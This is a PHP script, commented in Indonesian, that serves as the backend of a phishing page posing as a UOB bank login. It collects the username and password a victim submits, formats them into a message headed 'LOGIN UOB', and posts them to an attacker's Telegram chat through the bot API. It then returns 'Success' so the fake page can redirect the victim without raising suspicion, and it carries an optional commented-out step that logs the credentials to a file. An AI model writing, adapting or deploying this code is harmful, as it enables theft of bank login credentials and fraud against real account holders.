<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php ada dan mendefinisikan $id_bot serta $telegram_id
include "./send.php"; 

// ==================== ANTI-SPAM ====================
if (isset($_SESSION['last_submit']) && (time() - $_SESSION['last_submit'] < 5)) {
    http_response_code(429);
    echo "Terlalu cepat. Coba lagi nanti.";
    exit;
}
$_SESSION['last_submit'] = time();

// ==================== AMBIL DATA FORM (POST STANDARD) ====================
// Mengambil data langsung dari $_POST karena dikirim via AJAX form-default
$userName = isset($_POST['userName']) ? htmlspecialchars($_POST['userName']) : 'Tidak ada';
$password = isset($_POST['password']) ? htmlspecialchars($_POST['password']) : 'Tidak ada';

// (Opsional) Simpan log sederhana ke file txt untuk debugging jika diperlukan
// $log = "User: {$userName} | Pass: {$password} | Time: " . date('Y-m-d H:i:s') . "\n";
// file_put_contents('log_data.txt', $log, FILE_APPEND);

// ==================== FORMAT PESAN TELEGRAM ====================
// Pesan hanya berisi Username dan Password sesuai permintaan
$message = "*LOGIN UOB*\n\n";
$message .= "*Username* : `{$userName}`\n";
$message .= "*Password* : `{$password}`";

// ==================== KIRIM TELEGRAM ====================
if (isset($id_bot) && isset($telegram_id)) {
    $url = "https://api.telegram.org/bot{$id_bot}/sendMessage";
    
    $postData = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'Markdown',
        'disable_web_page_preview' => true
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false); 
    
    $response = curl_exec($ch);
    curl_close($ch);
    
    // Tidak perlu mengecek response secara ketat agar redirect tetap berjalan lancar
} else {
    // Jika config bot tidak ditemukan, catat error di server log
    error_log("Error: Bot ID atau Chat ID tidak ditemukan di send.php");
}

// Return response sukses ke AJAX JavaScript agar bisa redirect
http_response_code(200);
echo "Success";
?>
